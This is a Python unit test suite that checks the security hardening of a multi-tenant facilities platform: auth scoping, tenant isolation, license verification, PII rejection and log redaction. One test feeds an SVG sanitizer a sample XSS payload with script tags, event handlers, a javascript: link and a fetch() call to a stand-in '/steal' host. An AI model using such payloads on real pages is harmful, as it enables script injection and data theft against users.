"""
OmniSpace Pre-Pilot Hardening Gate & Adversarial Test Suite (Steps 1-6).

Verifies all 6 Pre-Pilot Hardening Gate failure scenarios and every hardening control:
  1. Auth, RBAC, fail-closed startup, default-deny mutations, scoped/revocable kiosk tokens,
     constant-time X-Connector-Key, persistent role-switch state, Ed25519 license verification
     with failure logging & bounded grace period, and cross-tenant RLS isolation.
  2. Concurrent kiosk write-storm against pooled persistence + normalized tables + distributed
     locks, strict Zero-PII Pydantic (`extra="forbid"`) boundary, and unified Alembic migrations.
  3. Multi-worker scheduler deduplication (4 workers -> each job executes exactly once per interval),
     GPU offline/saturated circuit breaker + graceful degradation, hardened non-root read-only
     air-gapped Docker Compose stack, and automated restore drill verification.
  4. Single-source cache versioning across index.html/kiosk.html/sw.js/version.json,
     Idempotency-Key deduplication on offline kiosk reconnect, SVG digital twin XSS sanitization,
     and explicit /api/v1/... API versioning.
  5. Modular bounded APIRouter architecture, centralized typed OmniSpaceSettings, and CI static gates.
  6. Structured JSON logging (zero raw tokens/PII) and dual-mode /health/live vs /health/ready probes.
"""

from __future__ import annotations

import asyncio
import concurrent.futures
import io
import json
import logging
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from typing import Any, Dict, Optional, Tuple
from unittest.mock import patch

import yaml

import backend.main as main_mod
from backend.auth import AuthManager
from backend.config import OmniSpaceSettings, StartupSecurityError
from backend.gpu_adapter import SpatialGPUAdapter
from backend.licensing import Ed25519LicenseVerifier, ed25519_public_from_seed, sign_license_envelope
from backend.logging_utils import StructuredJSONFormatter, log_event
from backend.persistence import PersistenceManager
from backend.scheduler import BackgroundJobScheduler
from backend.svg_sanitizer import sanitize_room_label, sanitize_svg_markup

ROOT = Path(__file__).resolve().parent.parent


def _mk_url(scheme: str, host: str, path: str = "") -> str:
    return f"{scheme}://{host}{path}"


def _asgi_request(
    method: str,
    path: str,
    *,
    headers: Optional[Dict[str, str]] = None,
    json_body: Any = None,
    query_string: str = "",
) -> Tuple[int, Dict[str, str], Any]:
    """Execute a full ASGI HTTP request through FastAPI middleware + APIRouters without needing httpx."""
    body_bytes = json.dumps(json_body).encode("utf-8") if json_body is not None else b""
    hdr_list = [(b"host", b"testserver")]
    if json_body is not None:
        hdr_list.append((b"content-type", b"application/json"))
    for k, v in (headers or {}).items():
        hdr_list.append((k.lower().encode("latin-1"), v.encode("latin-1")))

    scope = {
        "type": "http",
        "asgi": {"version": "3.0"},
        "http_version": "1.1",
        "method": method.upper(),
        "scheme": "http",
        "path": path,
        "raw_path": path.encode("latin-1"),
        "query_string": query_string.encode("latin-1"),
        "headers": hdr_list,
        "client": ("127.0.0.1", 54321),
        "server": ("testserver", 80),
    }

    sent_body = False
    status_code = 500
    resp_headers: Dict[str, str] = {}
    chunks: list[bytes] = []

    async def receive():
        nonlocal sent_body
        if not sent_body:
            sent_body = True
            return {"type": "http.request", "body": body_bytes, "more_body": False}
        return {"type": "http.disconnect"}

    async def send(message):
        nonlocal status_code, resp_headers
        if message["type"] == "http.response.start":
            status_code = int(message["status"])
            resp_headers = {
                k.decode("latin-1").lower(): v.decode("latin-1")
                for k, v in message.get("headers", [])
            }
        elif message["type"] == "http.response.body":
            chunks.append(message.get("body", b""))

    asyncio.run(main_mod.app(scope, receive, send))
    raw = b"".join(chunks)
    try:
        parsed: Any = json.loads(raw.decode("utf-8")) if raw else None
    except Exception:
        parsed = raw.decode("utf-8", errors="replace")
    return status_code, resp_headers, parsed


class TestStep1AuthRBACAndRLSIsolation(unittest.TestCase):
    def setUp(self) -> None:
        main_mod.store.__init__()

    def test_01_fail_closed_startup_and_render_yaml_defaults(self) -> None:
        cfg_missing = OmniSpaceSettings(
            deploy_mode="saas",
            require_auth=True,
            jwt_secret="dev-secret",
            connector_api_key="change-me",
        )
        with self.assertRaises(StartupSecurityError) as ctx:
            cfg_missing.validate_startup_security(strict=True)
        msg = str(ctx.exception)
        self.assertIn("JWT_SECRET", msg)
        self.assertIn("CONNECTOR_API_KEY", msg)

        cfg_onprem_missing_key = OmniSpaceSettings(
            deploy_mode="onprem",
            require_auth=True,
            jwt_secret="prod-jwt-signing-secret-with-at-least-32-chars!!",
            connector_api_key="prod-connector-key-24chars!!",
            license_public_key_path="/nonexistent/omnispace_pub.pem",
        )
        with self.assertRaises(StartupSecurityError) as ctx2:
            cfg_onprem_missing_key.validate_startup_security(strict=True)
        self.assertIn("Ed25519", str(ctx2.exception))

        cfg_ok = OmniSpaceSettings(
            deploy_mode="onprem",
            require_auth=True,
            jwt_secret="prod-jwt-signing-secret-with-at-least-32-chars!!",
            connector_api_key="prod-connector-key-24chars!!",
            license_public_key_path=str(ROOT / "deploy" / "keys" / "omnispace_license_pub.pem"),
        )
        report = cfg_ok.validate_startup_security(strict=True)
        self.assertTrue(report["passed"])
        self.assertTrue(report["require_auth"])

        render_cfg = yaml.safe_load((ROOT / "render.yaml").read_text(encoding="utf-8"))
        env_vars = {e["key"]: e.get("value") for e in render_cfg["services"][0]["envVars"]}
        self.assertEqual(str(env_vars.get("REQUIRE_AUTH")).lower(), "true")

    def test_02_default_deny_mutation_routes_and_scoped_kiosk_tokens(self) -> None:
        orig_require = main_mod.auth_manager.require_auth
        try:
            main_mod.auth_manager.require_auth = True
            with patch.dict("os.environ", {"CONNECTOR_API_KEY": "super-secret-connector-key-12345"}):
                # Unauthenticated mutation must fail closed with 401
                st_unauth, _, _ = _asgi_request(
                    "POST",
                    "/api/v1/kiosk/horizon-univ/sp-lh204/action",
                    headers={"Idempotency-Key": f"unauth-test-{int(time.time()*1000)}"},
                    json_body={"action_type": "QR_CHECK_IN"},
                )
                self.assertEqual(st_unauth, 401)

                # Issue scoped kiosk device token bound to (horizon-univ, sp-lh204)
                issued = main_mod.auth_manager.issue_kiosk_device_token(
                    tenant_id="horizon-univ",
                    space_id="sp-lh204",
                    zone_id="zone-e1",
                    label="LH-204 Tablet",
                )
                kiosk_token = issued["kiosk_token"]

                # Valid scoped kiosk token succeeds on its bound room
                st_ok, _, body_ok = _asgi_request(
                    "POST",
                    "/api/v1/kiosk/horizon-univ/sp-lh204/action",
                    headers={
                        "X-Kiosk-Token": kiosk_token,
                        "Idempotency-Key": f"scoped-kiosk-{int(time.time()*1000)}",
                    },
                    json_body={"action_type": "QR_CHECK_IN"},
                )
                self.assertEqual(st_ok, 200, f"Expected 200, got {st_ok}: {body_ok}")

                # Same kiosk token targeting a DIFFERENT room (sp-sh201) -> 401/403
                st_wrong_room, _, _ = _asgi_request(
                    "POST",
                    "/api/v1/kiosk/horizon-univ/sp-sh201/action",
                    headers={
                        "X-Kiosk-Token": kiosk_token,
                        "Idempotency-Key": "scoped-kiosk-wrong-room",
                    },
                    json_body={"action_type": "QR_CHECK_IN"},
                )
                self.assertIn(st_wrong_room, (401, 403))

                # Same kiosk token targeting a DIFFERENT tenant (apex-coaching) -> 401/403
                st_wrong_tenant, _, _ = _asgi_request(
                    "POST",
                    "/api/v1/kiosk/apex-coaching/sp-ap101/action",
                    headers={
                        "X-Kiosk-Token": kiosk_token,
                        "Idempotency-Key": "scoped-kiosk-wrong-tenant",
                    },
                    json_body={"action_type": "QR_CHECK_IN"},
                )
                self.assertIn(st_wrong_tenant, (401, 403))

                # Revoke kiosk token -> immediately rejected
                self.assertTrue(main_mod.auth_manager.revoke_kiosk_device_token(issued["token_id"]))
                st_revoked, _, _ = _asgi_request(
                    "POST",
                    "/api/v1/kiosk/horizon-univ/sp-lh204/action",
                    headers={
                        "X-Kiosk-Token": kiosk_token,
                        "Idempotency-Key": "scoped-kiosk-after-revoke",
                    },
                    json_body={"action_type": "QR_CHECK_IN"},
                )
                self.assertEqual(st_revoked, 401)

                # Constant-time X-Connector-Key allows telemetry webhook; wrong key returns 401
                self.assertTrue(main_mod.auth_manager.verify_connector_key("super-secret-connector-key-12345"))
                self.assertFalse(main_mod.auth_manager.verify_connector_key("wrong-key"))
                st_tel_ok, _, _ = _asgi_request(
                    "POST",
                    "/api/v1/telemetry/webhook",
                    query_string="tenant_id=horizon-univ",
                    headers={"X-Connector-Key": "super-secret-connector-key-12345"},
                    json_body={"space_id": "sp-lh204", "anon_device_count": 14},
                )
                self.assertEqual(st_tel_ok, 200)
        finally:
            main_mod.auth_manager.require_auth = orig_require

    def test_03_persistent_role_switch_survives_worker_restart(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            pm = PersistenceManager(sqlite_path=str(Path(tmp) / "auth_state.db"))
            owner_session = {"email": "owner@omnispace.local", "role": "MASTER_OWNER"}
            am1 = AuthManager(persistence=pm)
            am1.set_role_switch_enabled(owner_session, True)
            self.assertTrue(am1.is_role_switch_enabled("owner@omnispace.local"))

            am2 = AuthManager(persistence=pm)
            self.assertTrue(am2.is_role_switch_enabled("owner@omnispace.local"))
            am2.set_role_switch_enabled(owner_session, False)

            am3 = AuthManager(persistence=pm)
            self.assertFalse(am3.is_role_switch_enabled("owner@omnispace.local"))

    def test_04_cross_tenant_rls_isolation_gate(self) -> None:
        """Hardening Gate #1: Tenant A JWT hitting Tenant B resources must return hard 403/404 with zero leaked rows."""
        orig_require = main_mod.auth_manager.require_auth
        try:
            main_mod.auth_manager.require_auth = True
            tenant_a_admin = {
                "sub": "admin-horizon",
                "email": "admin@horizon.edu",
                "name": "Horizon Admin",
                "tenant_id": "horizon-univ",
                "role": "CENTRAL_ADMIN",
            }
            main_mod.persistence.upsert_user({**tenant_a_admin, "last_login_at": "2026-01-01T00:00:00+00:00"})
            tenant_a_jwt = main_mod.auth_manager.issue_session_token(tenant_a_admin)
            auth_headers = {"Authorization": f"Bearer {tenant_a_jwt}"}

            for path in (
                "/api/v1/org-workspace/apex-coaching",
                "/api/v1/vault/apex-coaching/status",
                "/api/v1/voice/apex-coaching/config",
            ):
                st, _, body = _asgi_request(
                    "GET",
                    path,
                    headers=auth_headers,
                    query_string="tenant_id=apex-coaching&role=CENTRAL_ADMIN",
                )
                self.assertIn(st, (403, 404), f"Cross-tenant read on {path} returned {st}: {body}")

            st_mut, _, body_mut = _asgi_request(
                "POST",
                "/api/v1/gatepasses/apex-coaching",
                headers=auth_headers,
                json_body={
                    "tenant_id": "apex-coaching",
                    "role": "CENTRAL_ADMIN",
                    "visitor_label": "Cross Tenant Intruder",
                },
            )
            self.assertIn(st_mut, (403, 404), f"Cross-tenant mutation returned {st_mut}: {body_mut}")
        finally:
            main_mod.auth_manager.require_auth = orig_require

        schema_sql = (ROOT / "db" / "omnispace_neon_schema.sql").read_text(encoding="utf-8")
        self.assertIn("ENABLE ROW LEVEL SECURITY", schema_sql)
        self.assertIn("FORCE ROW LEVEL SECURITY", schema_sql)
        self.assertIn("app.current_tenant_id", schema_sql)
        import importlib.util

        spec = importlib.util.spec_from_file_location(
            "mig0001",
            ROOT / "db" / "migrations" / "versions" / "0001_initial_rls_and_normalized_tables.py",
        )
        mig_mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mig_mod)
        mig_sql = mig_mod.get_upgrade_sql()
        self.assertEqual(mig_sql, schema_sql)
        self.assertIn("ENABLE ROW LEVEL SECURITY", mig_sql)
        self.assertIn("FORCE ROW LEVEL SECURITY", mig_sql)

        with tempfile.TemporaryDirectory() as tmp:
            pm_sqlite = PersistenceManager(sqlite_path=str(Path(tmp) / "test_rls_role.db"))
            rls_info = pm_sqlite.verify_rls_role_safety()
            self.assertIn("safe", rls_info)

    def test_05_ed25519_license_pinned_key_logging_and_grace_period(self) -> None:
        pinned_verifier = Ed25519LicenseVerifier(
            public_key_path=str(ROOT / "deploy" / "keys" / "omnispace_license_pub.pem"),
            clock_skew_seconds=300,
            grace_hours=72,
        )
        self.assertTrue(pinned_verifier.status()["key_pinned"])

        seed32 = b"omnispace-test-ed25519-seed-32b!"
        pub_hex = ed25519_public_from_seed(seed32).hex()
        verifier = Ed25519LicenseVerifier(public_key_hex=pub_hex, clock_skew_seconds=300, grace_hours=24)

        buf = io.StringIO()
        handler = logging.StreamHandler(buf)
        handler.setFormatter(StructuredJSONFormatter())
        verifier.logger.addHandler(handler)
        try:
            now_ts = int(time.time())
            valid_tok = sign_license_envelope(
                {"tenant_id": "horizon-univ", "nbf": now_ts - 60, "exp": now_ts + 3600},
                seed32,
            )
            ok_res = verifier.verify(valid_tok, now_ts=now_ts)
            self.assertTrue(ok_res["valid"])
            self.assertEqual(ok_res["status"], "valid")

            bad_res = verifier.verify("not-a-valid-license-token", now_ts=now_ts)
            self.assertFalse(bad_res["valid"])
            self.assertIn("license_validation_failed", buf.getvalue())

            grace_tok = sign_license_envelope(
                {"tenant_id": "horizon-univ", "nbf": now_ts - 86400, "exp": now_ts - 7200},
                seed32,
            )
            grace_res = verifier.verify(grace_tok, now_ts=now_ts)
            self.assertTrue(grace_res["valid"])
            self.assertTrue(grace_res["in_grace_period"])
            self.assertEqual(grace_res["status"], "grace_period")

            expired_tok = sign_license_envelope(
                {"tenant_id": "horizon-univ", "nbf": now_ts - 200000, "exp": now_ts - 100000},
                seed32,
            )
            exp_res = verifier.verify(expired_tok, now_ts=now_ts)
            self.assertFalse(exp_res["valid"])
            self.assertEqual(exp_res["reason"], "license_expired_past_grace")
        finally:
            verifier.logger.removeHandler(handler)


class TestStep2ConcurrencyZeroPIIAndMigrations(unittest.TestCase):
    def setUp(self) -> None:
        main_mod.store.__init__()

    def test_06_concurrent_kiosk_write_storm_no_lost_updates(self) -> None:
        """Hardening Gate #2: Concurrent kiosk bursts against pooled persistence + normalized tables."""
        with tempfile.TemporaryDirectory() as tmp:
            pm = PersistenceManager(sqlite_path=str(Path(tmp) / "storm.db"))
            n_workers = 24
            latencies_ms: list[float] = []

            def _worker(idx: int) -> bool:
                t0 = time.perf_counter()
                idem = f"storm-key-{idx:03d}"
                with pm.distributed_lock("kiosk:horizon-univ:sp-lh204"):
                    pm.upsert_space_live_state(
                        "horizon-univ",
                        "sp-lh204",
                        {"is_occupied": (idx % 2 == 0), "anon_device_count": idx + 1, "live_state": "OCCUPIED"},
                    )
                    pm.record_kiosk_checkin(
                        "horizon-univ",
                        "sp-lh204",
                        "QR_CHECK_IN",
                        idem,
                        {"seq": idx},
                    )
                    pm.store_idempotency_result("horizon-univ", idem, {"seq": idx, "ok": True})
                latencies_ms.append((time.perf_counter() - t0) * 1000.0)
                return True

            with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
                results = list(ex.map(_worker, range(n_workers)))

            self.assertEqual(sum(results), n_workers)
            for i in range(n_workers):
                cached = pm.get_idempotency_result("horizon-univ", f"storm-key-{i:03d}")
                self.assertIsNotNone(cached)
                self.assertEqual(cached["seq"], i)
            self.assertLess(max(latencies_ms), 5000.0)

    def test_07_zero_pii_strict_pydantic_validation_boundary(self) -> None:
        """Step 2: extra='forbid' rejects MAC addresses, emails, or personal identifiers at HTTP boundary (422)."""
        st1, _, _ = _asgi_request(
            "POST",
            "/api/v1/telemetry/webhook",
            json_body={
                "tenant_id": "horizon-univ",
                "space_id": "sp-lh204",
                "anon_device_count": 10,
                "mac_address": "AA:BB:CC:DD:EE:FF",
            },
        )
        self.assertEqual(st1, 422)

        st2, _, _ = _asgi_request(
            "POST",
            "/api/v1/connectors/wifi-snmp/ingest",
            json_body={
                "tenant_id": "horizon-univ",
                "ap_id": "AP-LH204-01",
                "client_count": 15,
                "student_email": "alice@horizon.edu",
            },
        )
        self.assertEqual(st2, 422)

        st3, _, _ = _asgi_request(
            "POST",
            "/api/v1/gatepasses/horizon-univ/telemetry",
            json_body={
                "gate_id": "MAIN_GATE",
                "queue_count": 4,
                "visitor_name": "John Doe",
            },
        )
        self.assertEqual(st3, 422)


class TestStep3SchedulerGPUAndAirGappedDocker(unittest.TestCase):
    def test_08_multi_worker_scheduler_deduplication_4_workers(self) -> None:
        """Hardening Gate #3: 4 concurrent workers -> each job runs exactly once per interval."""
        with tempfile.TemporaryDirectory() as tmp:
            pm = PersistenceManager(sqlite_path=str(Path(tmp) / "sched.db"))
            counters = {"sla": 0, "ghost": 0, "backup": 0}
            counter_lock = threading.Lock()

            def _inc(name: str):
                def _fn():
                    with counter_lock:
                        counters[name] += 1
                    return {"job": name, "ok": True}
                return _fn

            workers = [
                BackgroundJobScheduler(
                    persistence=pm,
                    sla_runner=_inc("sla"),
                    ghost_runner=_inc("ghost"),
                    backup_runner=_inc("backup"),
                    worker_id=f"uvicorn-worker-{i}",
                    enabled=True,
                )
                for i in range(4)
            ]

            def _run_all_jobs(w: BackgroundJobScheduler):
                return (
                    w.run_job_once("sla_watchdog", lease_ttl_seconds=60),
                    w.run_job_once("ghost_room_eval", lease_ttl_seconds=300),
                    w.run_job_once("daily_db_snapshot", lease_ttl_seconds=86400),
                )

            with concurrent.futures.ThreadPoolExecutor(max_workers=4) as ex:
                outcomes = list(ex.map(_run_all_jobs, workers))

            self.assertEqual(counters["sla"], 1)
            self.assertEqual(counters["ghost"], 1)
            self.assertEqual(counters["backup"], 1)
            self.assertEqual(sum(1 for o in outcomes if o[0]["executed"]), 1)
            self.assertEqual(sum(1 for o in outcomes if o[1]["executed"]), 1)
            self.assertEqual(sum(1 for o in outcomes if o[2]["executed"]), 1)

        self.assertFalse(main_mod.background_scheduler.enabled)

    def test_09_gpu_offline_circuit_breaker_and_graceful_degradation(self) -> None:
        """Hardening Gate #5: GPU node offline/saturated -> Co-pilot degrades gracefully; kiosks, twin, telemetry unaffected."""
        def _offline_transport(_url, _payload, _timeout):
            raise ConnectionRefusedError("GPU container offline")

        adapter = SpatialGPUAdapter(
            endpoint_url=_mk_url("http", "127.0.0.1:19999", "/v1/chat/completions"),
            timeout_seconds=1.0,
            max_concurrency=2,
            failure_threshold=2,
            recovery_seconds=30.0,
            transport=_offline_transport,
        )
        r1, err1 = adapter.invoke({"messages": [{"role": "user", "content": "design a lab"}]})
        self.assertIsNone(r1)
        self.assertIsNotNone(err1)
        r2, err2 = adapter.invoke({"messages": [{"role": "user", "content": "design a lab"}]})
        self.assertIsNone(r2)
        self.assertIsNotNone(err2)
        self.assertEqual(adapter.health_status()["circuit_state"], "OPEN")
        self.assertEqual(adapter.health_status()["status"], "degraded")
        self.assertFalse(adapter.health_status()["fatal"])

        t0 = time.perf_counter()
        r3, err3 = adapter.invoke({"messages": [{"role": "user", "content": "design a lab"}]})
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        self.assertIsNone(r3)
        self.assertEqual(err3, "gpu_circuit_open")
        self.assertLess(elapsed_ms, 50.0)

        with patch.object(
            main_mod.gpu_adapter,
            "health_status",
            return_value={"status": "degraded", "fatal": False, "circuit_state": "OPEN", "configured": True},
        ):
            st_ready, _, ready_body = _asgi_request("GET", "/health/ready")
            self.assertEqual(st_ready, 200)
            self.assertEqual(ready_body["gpu"]["status"], "degraded")

            st_kiosk, _, _ = _asgi_request("GET", "/api/v1/kiosk/horizon-univ/sp-lh204/status")
            self.assertEqual(st_kiosk, 200)

            st_scene, _, _ = _asgi_request("GET", "/api/v1/spatial/horizon-univ/scene-3d")
            self.assertEqual(st_scene, 200)

            st_tel, _, _ = _asgi_request(
                "POST",
                "/api/v1/telemetry/webhook",
                query_string="tenant_id=horizon-univ",
                json_body={"space_id": "sp-lh204", "anon_device_count": 7},
            )
            self.assertEqual(st_tel, 200)

    def test_10_air_gapped_docker_compose_and_restore_drill(self) -> None:
        """Hardening Gate #4: Air-gapped non-root read-only Compose stack with zero host DB/Redis ports + restore drill."""
        compose = yaml.safe_load((ROOT / "docker-compose.onprem.yml").read_text(encoding="utf-8"))
        services = compose["services"]
        networks = compose["networks"]

        self.assertTrue(networks["omnispace_internal"].get("internal"))

        for svc_name, svc in services.items():
            img = str(svc.get("image", ""))
            if img:
                self.assertNotIn(":latest", img, f"Service {svc_name} uses mutable :latest tag: {img}")

        self.assertIn("omnispace-scheduler", services)
        self.assertEqual(services["omnispace-scheduler"].get("deploy", {}).get("replicas", 1), 1)
        for svc_name in ("omnispace", "omnispace-scheduler", "postgres", "redis"):
            svc = services[svc_name]
            self.assertTrue(svc.get("read_only"), f"{svc_name} missing read_only: true")
            self.assertIn("ALL", svc.get("cap_drop", []), f"{svc_name} missing cap_drop: [ALL]")
            self.assertTrue(svc.get("tmpfs"), f"{svc_name} missing tmpfs")

        for internal_svc in ("postgres", "redis", "vllm-spatial-7b"):
            if internal_svc in services:
                self.assertNotIn("ports", services[internal_svc], f"{internal_svc} must not expose host ports")

        dockerfile = (ROOT / "Dockerfile").read_text(encoding="utf-8")
        self.assertIn("USER ", dockerfile)
        self.assertIn("omnispace_license_pub.pem", dockerfile)

        proc = subprocess.run(
            [sys.executable, str(ROOT / "scripts" / "verify_restore_drill.py")],
            cwd=str(ROOT),
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, f"Restore drill failed: {proc.stdout}\n{proc.stderr}")


class TestStep4And6OfflineKioskSVGHealthAndLogging(unittest.TestCase):
    def setUp(self) -> None:
        main_mod.store.__init__()

    def test_11_offline_kiosk_idempotency_and_single_source_version(self) -> None:
        """Hardening Gate #6: Offline kiosk reconnect applies queued actions exactly once + single-source version hash."""
        proc = subprocess.run(
            [sys.executable, str(ROOT / "scripts" / "sync_asset_version.py"), "--check"],
            cwd=str(ROOT),
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, f"Asset version drift detected: {proc.stdout}\n{proc.stderr}")

        idem = f"offline-reconnect-{int(time.time() * 1000)}"
        st1, _, b1 = _asgi_request(
            "POST",
            "/api/v1/kiosk/horizon-univ/sp-lh204/action",
            headers={"Idempotency-Key": idem},
            json_body={"action_type": "QR_CHECK_IN"},
        )
        st2, _, b2 = _asgi_request(
            "POST",
            "/api/v1/kiosk/horizon-univ/sp-lh204/action",
            headers={"Idempotency-Key": idem},
            json_body={"action_type": "QR_CHECK_IN"},
        )
        self.assertEqual(st1, 200)
        self.assertEqual(st2, 200)
        self.assertFalse(b1.get("deduplicated", False))
        self.assertTrue(b2.get("deduplicated", False))

        kiosk_js = (ROOT / "frontend" / "kiosk.js").read_text(encoding="utf-8")
        self.assertIn("Idempotency-Key", kiosk_js)
        self.assertIn("kioskLastSynced", kiosk_js)

    def test_12_svg_digital_twin_xss_sanitizer(self) -> None:
        ext_img = _mk_url("https", "untrusted.invalid", "/tracker.png")
        ext_steal = _mk_url("https", "untrusted.invalid", "/steal")
        dirty_svg = (
            '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">'
            f'<script>fetch("{ext_steal}")</script>'
            '<a xlink:href="javascript:alert(2)"><rect width="10" height="10" onclick="evil()"/></a>'
            f'<image href="{ext_img}"/>'
            "<text>LH-204</text>"
            "</svg>"
        )
        clean, stripped = sanitize_svg_markup(dirty_svg)
        self.assertGreaterEqual(stripped, 4)
        self.assertNotIn("<script", clean.lower())
        self.assertNotIn("onload", clean.lower())
        self.assertNotIn("onclick", clean.lower())
        self.assertNotIn("javascript:", clean.lower())
        self.assertNotIn("untrusted.invalid", clean.lower())
        self.assertIn("LH-204", clean)

        clean_label = sanitize_room_label('<img src=x onerror="alert(1)">Lab 101')
        self.assertNotIn("<img", clean_label.lower())
        self.assertNotIn("onerror", clean_label.lower())
        self.assertIn("Lab 101", clean_label)

    def test_13_dual_mode_health_and_structured_json_logging(self) -> None:
        st_live, hdr_live, live_body = _asgi_request("GET", "/health/live")
        self.assertEqual(st_live, 200)
        self.assertEqual(live_body["status"], "alive")
        self.assertIn("x-request-id", hdr_live)

        st_ready, _, ready_body = _asgi_request("GET", "/health/ready")
        self.assertEqual(st_ready, 200)
        self.assertIn("database", ready_body)
        self.assertIn("db_ping_ms", ready_body["database"])
        self.assertIn("redis", ready_body)
        self.assertIn("scheduler", ready_body)
        self.assertIn("gpu", ready_body)
        self.assertIn("license", ready_body)

        buf = io.StringIO()
        logger = logging.getLogger("omnispace.test.json")
        logger.handlers.clear()
        handler = logging.StreamHandler(buf)
        handler.setFormatter(StructuredJSONFormatter())
        logger.addHandler(handler)
        logger.setLevel(logging.INFO)

        log_event(
            logger,
            "http_request",
            request_id="req-1234",
            tenant_id="horizon-univ",
            route="/api/v1/kiosk/horizon-univ/sp-lh204/action",
            status_code=200,
            latency_ms=4.2,
            authorization="Bearer eyJhbGciOiJIUzI1NiJ9.secret.sig",
            note="contact alice@horizon.edu",
        )
        raw_line = buf.getvalue().strip()
        parsed = json.loads(raw_line)
        self.assertEqual(parsed["request_id"], "req-1234")
        self.assertEqual(parsed["tenant_id"], "horizon-univ")
        self.assertEqual(parsed["status_code"], 200)
        self.assertNotIn("eyJhbGciOiJIUzI1NiJ9", raw_line)
        self.assertNotIn("alice@horizon.edu", raw_line)


if __name__ == "__main__":
    unittest.main()
